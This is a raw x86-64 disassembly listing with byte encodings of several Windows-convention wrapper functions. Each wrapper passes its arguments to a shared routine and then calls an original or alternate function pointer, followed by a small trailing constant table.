000037a2: 5e                         pop rsi
000037a3: 5f                         pop rdi
000037a4: 41 5c                      pop r12
000037a6: 41 5d                      pop r13
000037a8: 41 5e                      pop r14
000037aa: 41 5f                      pop r15
000037ac: 5d                         pop rbp
000037ad: c3                         ret
000037ae: 66 90                      nop   ; GAS-encoding override (exact bytes)
000037b0: 0f b7 83 08 01 00 00       movzx eax, word ptr [rbx + 0x108]
000037b7: 66 85 c0                   test ax, ax
000037ba: 75 4c                      jne 0x3808
000037bc: 48 8b 45 68                mov rax, qword ptr [rbp + 0x68]
000037c0: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
000037c5: 49 89 f0                   mov r8, rsi
000037c8: 44 89 e2                   mov edx, r12d
000037cb: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
000037d0: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
000037d4: 4c 89 f1                   mov rcx, r14
000037d7: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
000037dc: 48 8b 45 60                mov rax, qword ptr [rbp + 0x60]
000037e0: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
000037e5: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
000037ea: 48 8b 45 50                mov rax, qword ptr [rbp + 0x50]
000037ee: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
000037f3: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
000037f6: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
000037fa: ff 93 00 01 00 00          call qword ptr [rbx + 0x100]
00003800: eb 9b                      jmp 0x379d
00003802: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003808: 89 44 24 58                mov dword ptr [rsp + 0x58], eax
0000380c: 48 8b 45 68                mov rax, qword ptr [rbp + 0x68]
00003810: 49 89 f0                   mov r8, rsi
00003813: 4c 89 f1                   mov rcx, r14
00003816: 48 8b 93 10 01 00 00       mov rdx, qword ptr [rbx + 0x110]
0000381d: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
00003821: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003826: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
0000382b: 48 8b 45 60                mov rax, qword ptr [rbp + 0x60]
0000382f: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003834: 44 89 e2                   mov edx, r12d
00003837: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
0000383c: 48 8b 45 50                mov rax, qword ptr [rbp + 0x50]
00003840: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
00003845: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
0000384a: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
0000384d: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003852: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003856: e8 ee c7 ff ff             call 0x49
0000385b: e9 3d ff ff ff             jmp 0x379d
00003860: 55                         push rbp
00003861: 48 89 e5                   mov rbp, rsp
00003864: 41 55                      push r13
00003866: 4d 89 c5                   mov r13, r8
00003869: 41 54                      push r12
0000386b: 49 89 d4                   mov r12, rdx
0000386e: 53                         push rbx
0000386f: 48 89 cb                   mov rbx, rcx
00003872: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003876: 48 81 ec a0 00 00 00       sub rsp, 0xa0
0000387d: 48 8b 81 88 00 00 00       mov rax, qword ptr [rcx + 0x88]
00003884: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00003889: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
0000388e: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00003893: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00003898: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
000038a0: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
000038a5: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
000038ae: e8 0d e6 ff ff             call 0x1ec0
000038b3: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
000038b7: 31 c0                      xor eax, eax
000038b9: 85 d2                      test edx, edx
000038bb: 75 1a                      jne 0x38d7
000038bd: 44 0f b7 83 c8 01 00 00    movzx r8d, word ptr [rbx + 0x1c8]
000038c5: 66 45 85 c0                test r8w, r8w
000038c9: 75 1d                      jne 0x38e8
000038cb: 4c 89 ea                   mov rdx, r13
000038ce: 4c 89 e1                   mov rcx, r12
000038d1: ff 93 c0 01 00 00          call qword ptr [rbx + 0x1c0]
000038d7: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000038db: 5b                         pop rbx
000038dc: 41 5c                      pop r12
000038de: 41 5d                      pop r13
000038e0: 5d                         pop rbp
000038e1: c3                         ret
000038e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000038e8: 4c 8b 8b d0 01 00 00       mov r9, qword ptr [rbx + 0x1d0]
000038ef: 4c 89 ea                   mov rdx, r13
000038f2: 4c 89 e1                   mov rcx, r12
000038f5: e8 55 c7 ff ff             call 0x4f
000038fa: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000038fe: 5b                         pop rbx
000038ff: 41 5c                      pop r12
00003901: 41 5d                      pop r13
00003903: 5d                         pop rbp
00003904: c3                         ret
00003905: 90                         nop
00003906: 90                         nop
00003907: 90                         nop
00003908: 90                         nop
00003909: 90                         nop
0000390a: 90                         nop
0000390b: 90                         nop
0000390c: 90                         nop
0000390d: 90                         nop
0000390e: 90                         nop
0000390f: 90                         nop
00003910: 55                         push rbp
00003911: 48 89 e5                   mov rbp, rsp
00003914: 41 55                      push r13
00003916: 45 89 c5                   mov r13d, r8d
00003919: 41 54                      push r12
0000391b: 49 89 d4                   mov r12, rdx
0000391e: 57                         push rdi
0000391f: 56                         push rsi
00003920: 4c 89 ce                   mov rsi, r9
00003923: 53                         push rbx
00003924: 48 89 cb                   mov rbx, rcx
00003927: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000392b: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00003932: 48 8b 81 90 01 00 00       mov rax, qword ptr [rcx + 0x190]
00003939: 48 8b 7d 30                mov rdi, qword ptr [rbp + 0x30]
0000393d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003942: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003947: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
0000394c: 44 89 c0                   mov eax, r8d
0000394f: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003954: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00003959: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
0000395c: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003964: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
0000396c: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
0000396f: 48 c7 44 24 58 06 00 00 00 mov qword ptr [rsp + 0x58], 6
00003978: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
0000397d: 48 89 7c 24 78             mov qword ptr [rsp + 0x78], rdi
00003982: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
0000398a: e8 31 e5 ff ff             call 0x1ec0
0000398f: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003993: 85 d2                      test edx, edx
00003995: 75 2c                      jne 0x39c3
00003997: 0f b7 83 98 01 00 00       movzx eax, word ptr [rbx + 0x198]
0000399e: 66 85 c0                   test ax, ax
000039a1: 75 2d                      jne 0x39d0
000039a3: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
000039a6: 49 89 f9                   mov r9, rdi
000039a9: 49 89 f0                   mov r8, rsi
000039ac: 44 89 ea                   mov edx, r13d
000039af: 4c 89 e1                   mov rcx, r12
000039b2: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
000039b6: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
000039b9: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000039bd: ff 93 90 01 00 00          call qword ptr [rbx + 0x190]
000039c3: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000039c7: 5b                         pop rbx
000039c8: 5e                         pop rsi
000039c9: 5f                         pop rdi
000039ca: 41 5c                      pop r12
000039cc: 41 5d                      pop r13
000039ce: 5d                         pop rbp
000039cf: c3                         ret
000039d0: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
000039d4: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
000039d7: 49 89 f9                   mov r9, rdi
000039da: 49 89 f0                   mov r8, rsi
000039dd: 48 8b 93 a0 01 00 00       mov rdx, qword ptr [rbx + 0x1a0]
000039e4: 4c 89 e1                   mov rcx, r12
000039e7: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
000039eb: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
000039ee: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
000039f3: 44 89 ea                   mov edx, r13d
000039f6: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000039fa: e8 46 c6 ff ff             call 0x45
000039ff: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003a03: 5b                         pop rbx
00003a04: 5e                         pop rsi
00003a05: 5f                         pop rdi
00003a06: 41 5c                      pop r12
00003a08: 41 5d                      pop r13
00003a0a: 5d                         pop rbp
00003a0b: c3                         ret
00003a0c: 90                         nop
00003a0d: 90                         nop
00003a0e: 90                         nop
00003a0f: 90                         nop
00003a10: 55                         push rbp
00003a11: 48 89 e5                   mov rbp, rsp
00003a14: 41 55                      push r13
00003a16: 4d 89 c5                   mov r13, r8
00003a19: 41 54                      push r12
00003a1b: 49 89 d4                   mov r12, rdx
00003a1e: 57                         push rdi
00003a1f: 56                         push rsi
00003a20: 4c 89 ce                   mov rsi, r9
00003a23: 53                         push rbx
00003a24: 48 89 cb                   mov rbx, rcx
00003a27: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003a2b: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00003a32: 48 8b 81 48 01 00 00       mov rax, qword ptr [rcx + 0x148]
00003a39: 48 8b 7d 38                mov rdi, qword ptr [rbp + 0x38]
00003a3d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003a42: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003a47: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003a4c: 8b 45 30                   mov eax, dword ptr [rbp + 0x30]
00003a4f: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00003a54: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003a59: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003a61: 48 c7 44 24 58 05 00 00 00 mov qword ptr [rsp + 0x58], 5
00003a6a: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003a6f: 48 89 44 24 78             mov qword ptr [rsp + 0x78], rax
00003a74: 48 89 bc 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdi
00003a7c: e8 3f e4 ff ff             call 0x1ec0
00003a81: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003a85: 85 d2                      test edx, edx
00003a87: 75 24                      jne 0x3aad
00003a89: 0f b7 83 50 01 00 00       movzx eax, word ptr [rbx + 0x150]
00003a90: 66 85 c0                   test ax, ax
00003a93: 75 2b                      jne 0x3ac0
00003a95: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003a9a: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00003a9e: 49 89 f0                   mov r8, rsi
00003aa1: 4c 89 ea                   mov rdx, r13
00003aa4: 4c 89 e1                   mov rcx, r12
00003aa7: ff 93 48 01 00 00          call qword ptr [rbx + 0x148]
00003aad: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003ab1: 5b                         pop rbx
00003ab2: 5e                         pop rsi
00003ab3: 5f                         pop rdi
00003ab4: 41 5c                      pop r12
00003ab6: 41 5d                      pop r13
00003ab8: 5d                         pop rbp
00003ab9: c3                         ret
00003aba: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003ac0: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003ac5: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00003ac9: 49 89 f0                   mov r8, rsi
00003acc: 4c 89 e1                   mov rcx, r12
00003acf: 48 8b 93 58 01 00 00       mov rdx, qword ptr [rbx + 0x158]
00003ad6: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003ada: 48 89 54 24 30             mov qword ptr [rsp + 0x30], rdx
00003adf: 4c 89 ea                   mov rdx, r13
00003ae2: e8 5c c5 ff ff             call 0x43
00003ae7: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003aeb: 5b                         pop rbx
00003aec: 5e                         pop rsi
00003aed: 5f                         pop rdi
00003aee: 41 5c                      pop r12
00003af0: 41 5d                      pop r13
00003af2: 5d                         pop rbp
00003af3: c3                         ret
00003af4: 90                         nop
00003af5: 90                         nop
00003af6: 90                         nop
00003af7: 90                         nop
00003af8: 90                         nop
00003af9: 90                         nop
00003afa: 90                         nop
00003afb: 90                         nop
00003afc: 90                         nop
00003afd: 90                         nop
00003afe: 90                         nop
00003aff: 90                         nop
00003b00: 48 83 ec 48                sub rsp, 0x48
00003b04: 0f b7 81 f8 01 00 00       movzx eax, word ptr [rcx + 0x1f8]
00003b0b: 49 89 d2                   mov r10, rdx
00003b0e: 44 89 c2                   mov edx, r8d
00003b11: 4c 8b 5c 24 78             mov r11, qword ptr [rsp + 0x78]
00003b16: 4d 89 c8                   mov r8, r9
00003b19: 44 8b 4c 24 70             mov r9d, dword ptr [rsp + 0x70]
00003b1e: 66 85 c0                   test ax, ax
00003b21: 75 1d                      jne 0x3b40
00003b23: 4c 89 5c 24 70             mov qword ptr [rsp + 0x70], r11
00003b28: 48 8b 81 f0 01 00 00       mov rax, qword ptr [rcx + 0x1f0]
00003b2f: 4c 89 d1                   mov rcx, r10
00003b32: 48 83 c4 48                add rsp, 0x48
00003b36: ff e0                      jmp rax
00003b38: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003b40: 48 8b 89 00 02 00 00       mov rcx, qword ptr [rcx + 0x200]
00003b47: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003b4b: 4c 89 5c 24 20             mov qword ptr [rsp + 0x20], r11
00003b50: 48 89 4c 24 30             mov qword ptr [rsp + 0x30], rcx
00003b55: 4c 89 d1                   mov rcx, r10
00003b58: e8 f6 c4 ff ff             call 0x53
00003b5d: 48 83 c4 48                add rsp, 0x48
00003b61: c3                         ret
00003b62: 90                         nop
00003b63: 90                         nop
00003b64: 90                         nop
00003b65: 90                         nop
00003b66: 90                         nop
00003b67: 90                         nop
00003b68: 90                         nop
00003b69: 90                         nop
00003b6a: 90                         nop
00003b6b: 90                         nop
00003b6c: 90                         nop
00003b6d: 90                         nop
00003b6e: 90                         nop
00003b6f: 90                         nop
00003b70: 55                         push rbp
00003b71: 48 89 e5                   mov rbp, rsp
00003b74: 41 55                      push r13
00003b76: 4d 89 c5                   mov r13, r8
00003b79: 41 54                      push r12
00003b7b: 49 89 d4                   mov r12, rdx
00003b7e: 56                         push rsi
00003b7f: 4c 89 ce                   mov rsi, r9
00003b82: 53                         push rbx
00003b83: 48 89 cb                   mov rbx, rcx
00003b86: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003b8a: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00003b91: 48 8b 81 80 00 00 00       mov rax, qword ptr [rcx + 0x80]
00003b98: 4c 89 44 24 60             mov qword ptr [rsp + 0x60], r8
00003b9d: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003ba2: 48 89 54 24 68             mov qword ptr [rsp + 0x68], rdx
00003ba7: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003bac: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003bb4: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003bb9: 48 c7 44 24 58 03 00 00 00 mov qword ptr [rsp + 0x58], 3
00003bc2: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003bc7: e8 f4 e2 ff ff             call 0x1ec0
00003bcc: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003bd0: 31 c0                      xor eax, eax
00003bd2: 85 d2                      test edx, edx
00003bd4: 75 26                      jne 0x3bfc
00003bd6: 0f b7 83 20 01 00 00       movzx eax, word ptr [rbx + 0x120]
00003bdd: 66 85 c0                   test ax, ax
00003be0: 75 2e                      jne 0x3c10
00003be2: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003be5: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
00003be9: 49 89 f0                   mov r8, rsi
00003bec: 4c 89 ea                   mov rdx, r13
00003bef: 4c 89 e1                   mov rcx, r12
00003bf2: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003bf6: ff 93 18 01 00 00          call qword ptr [rbx + 0x118]
00003bfc: 48 8d 65 e0                lea rsp, [rbp - 0x20]
00003c00: 5b                         pop rbx
00003c01: 5e                         pop rsi
00003c02: 41 5c                      pop r12
00003c04: 41 5d                      pop r13
00003c06: 5d                         pop rbp
00003c07: c3                         ret
00003c08: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003c10: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003c14: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003c17: 49 89 f0                   mov r8, rsi
00003c1a: 4c 89 e1                   mov rcx, r12
00003c1d: 48 8b 93 28 01 00 00       mov rdx, qword ptr [rbx + 0x128]
00003c24: 4c 8b 4d 30                mov r9, qword ptr [rbp + 0x30]
00003c28: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003c2c: 48 89 54 24 30             mov qword ptr [rsp + 0x30], rdx
00003c31: 4c 89 ea                   mov rdx, r13
00003c34: e8 12 c4 ff ff             call 0x4b
00003c39: 48 8d 65 e0                lea rsp, [rbp - 0x20]
00003c3d: 5b                         pop rbx
00003c3e: 5e                         pop rsi
00003c3f: 41 5c                      pop r12
00003c41: 41 5d                      pop r13
00003c43: 5d                         pop rbp
00003c44: c3                         ret
00003c45: 90                         nop
00003c46: 90                         nop
00003c47: 90                         nop
00003c48: 90                         nop
00003c49: 90                         nop
00003c4a: 90                         nop
00003c4b: 90                         nop
00003c4c: 90                         nop
00003c4d: 90                         nop
00003c4e: 90                         nop
00003c4f: 90                         nop
00003c50: 55                         push rbp
00003c51: 48 89 e5                   mov rbp, rsp
00003c54: 41 57                      push r15
00003c56: 41 56                      push r14
00003c58: 41 55                      push r13
00003c5a: 4d 89 c5                   mov r13, r8
00003c5d: 41 54                      push r12
00003c5f: 49 89 d4                   mov r12, rdx
00003c62: 57                         push rdi
00003c63: 4c 89 cf                   mov rdi, r9
00003c66: 56                         push rsi
00003c67: 53                         push rbx
00003c68: 48 89 cb                   mov rbx, rcx
00003c6b: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003c6f: 48 81 ec e0 00 00 00       sub rsp, 0xe0
00003c76: 48 8b 75 30                mov rsi, qword ptr [rbp + 0x30]
00003c7a: 4c 8b 75 50                mov r14, qword ptr [rbp + 0x50]
00003c7e: 48 8b 81 a8 01 00 00       mov rax, qword ptr [rcx + 0x1a8]
00003c85: 4c 8b 7d 58                mov r15, qword ptr [rbp + 0x58]
00003c89: 48 89 94 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdx
00003c91: 48 8d 54 24 70             lea rdx, [rsp + 0x70]
00003c96: 4c 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], r8
00003c9e: 4c 8d 44 24 6c             lea r8, [rsp + 0x6c]
00003ca3: 48 89 44 24 70             mov qword ptr [rsp + 0x70], rax
00003ca8: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003cac: c7 44 24 6c 00 00 00 00    mov dword ptr [rsp + 0x6c], 0
00003cb4: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
00003cbc: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003cc0: 48 c7 44 24 78 09 00 00 00 mov qword ptr [rsp + 0x78], 9
00003cc9: 48 89 84 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rax
00003cd1: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003cd4: 4c 89 8c 24 90 00 00 00    mov qword ptr [rsp + 0x90], r9
00003cdc: 48 89 b4 24 98 00 00 00    mov qword ptr [rsp + 0x98], rsi
00003ce4: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00003cec: 4c 89 b4 24 b8 00 00 00    mov qword ptr [rsp + 0xb8], r14
00003cf4: 4c 89 bc 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r15
00003cfc: e8 bf e1 ff ff             call 0x1ec0
00003d01: 8b 54 24 6c                mov edx, dword ptr [rsp + 0x6c]
00003d05: 85 d2                      test edx, edx
00003d07: 75 41                      jne 0x3d4a
00003d09: 0f b7 83 b0 01 00 00       movzx eax, word ptr [rbx + 0x1b0]
00003d10: 66 85 c0                   test ax, ax
00003d13: 75 4b                      jne 0x3d60
00003d15: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003d18: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003d1d: 49 89 f1                   mov r9, rsi
00003d20: 49 89 f8                   mov r8, rdi
00003d23: 4c 89 74 24 38             mov qword ptr [rsp + 0x38], r14
00003d28: 4c 89 ea                   mov rdx, r13
00003d2b: 4c 89 e1                   mov rcx, r12
00003d2e: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003d32: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003d36: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00003d3b: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003d3f: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003d44: ff 93 a8 01 00 00          call qword ptr [rbx + 0x1a8]
00003d4a: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00003d4e: 5b                         pop rbx
00003d4f: 5e                         pop rsi
00003d50: 5f                         pop rdi
00003d51: 41 5c                      pop r12
00003d53: 41 5d                      pop r13
00003d55: 41 5e                      pop r14
00003d57: 41 5f                      pop r15
00003d59: 5d                         pop rbp
00003d5a: c3                         ret
00003d5b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003d60: 89 44 24 48                mov dword ptr [rsp + 0x48], eax
00003d64: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003d67: 49 89 f1                   mov r9, rsi
00003d6a: 49 89 f8                   mov r8, rdi
00003d6d: 48 8b 93 b8 01 00 00       mov rdx, qword ptr [rbx + 0x1b8]
00003d74: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003d79: 4c 89 e1                   mov rcx, r12
00003d7c: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003d80: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003d84: 48 89 54 24 50             mov qword ptr [rsp + 0x50], rdx
00003d89: 4c 89 ea                   mov rdx, r13
00003d8c: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00003d91: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003d95: 4c 89 74 24 38             mov qword ptr [rsp + 0x38], r14
00003d9a: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003d9f: e8 a3 c2 ff ff             call 0x47
00003da4: eb a4                      jmp 0x3d4a
00003da6: 90                         nop
00003da7: 90                         nop
00003da8: 90                         nop
00003da9: 90                         nop
00003daa: 90                         nop
00003dab: 90                         nop
00003dac: 90                         nop
00003dad: 90                         nop
00003dae: 90                         nop
00003daf: 90                         nop
00003db0: 55                         push rbp
00003db1: 48 89 e5                   mov rbp, rsp
00003db4: 41 55                      push r13
00003db6: 4d 89 c5                   mov r13, r8
00003db9: 41 54                      push r12
00003dbb: 49 89 d4                   mov r12, rdx
00003dbe: 53                         push rbx
00003dbf: 48 89 cb                   mov rbx, rcx
00003dc2: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003dc6: 48 81 ec a0 00 00 00       sub rsp, 0xa0
00003dcd: 48 8b 81 90 00 00 00       mov rax, qword ptr [rcx + 0x90]
00003dd4: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00003dd9: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
00003dde: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00003de3: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00003de8: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00003df0: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00003df5: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
00003dfe: e8 bd e0 ff ff             call 0x1ec0
00003e03: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00003e07: 31 c0                      xor eax, eax
00003e09: 85 d2                      test edx, edx
00003e0b: 75 1a                      jne 0x3e27
00003e0d: 44 0f b7 83 e0 01 00 00    movzx r8d, word ptr [rbx + 0x1e0]
00003e15: 66 45 85 c0                test r8w, r8w
00003e19: 75 1d                      jne 0x3e38
00003e1b: 4c 89 ea                   mov rdx, r13
00003e1e: 4c 89 e1                   mov rcx, r12
00003e21: ff 93 d8 01 00 00          call qword ptr [rbx + 0x1d8]
00003e27: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00003e2b: 5b                         pop rbx
00003e2c: 41 5c                      pop r12
00003e2e: 41 5d                      pop r13
00003e30: 5d                         pop rbp
00003e31: c3                         ret
00003e32: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003e38: 4c 8b 8b e8 01 00 00       mov r9, qword ptr [rbx + 0x1e8]
00003e3f: 4c 89 ea                   mov rdx, r13
00003e42: 4c 89 e1                   mov rcx, r12
00003e45: e8 07 c2 ff ff             call 0x51
00003e4a: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00003e4e: 5b                         pop rbx
00003e4f: 41 5c                      pop r12
00003e51: 41 5d                      pop r13
00003e53: 5d                         pop rbp
00003e54: c3                         ret
00003e55: 90                         nop
00003e56: 90                         nop
00003e57: 90                         nop
00003e58: 90                         nop
00003e59: 90                         nop
00003e5a: 90                         nop
00003e5b: 90                         nop
00003e5c: 90                         nop
00003e5d: 90                         nop
00003e5e: 90                         nop
00003e5f: 90                         nop

; --- trailing constant table at 0x3e60 (32 bytes) ---
00003e60: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
00003e70: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
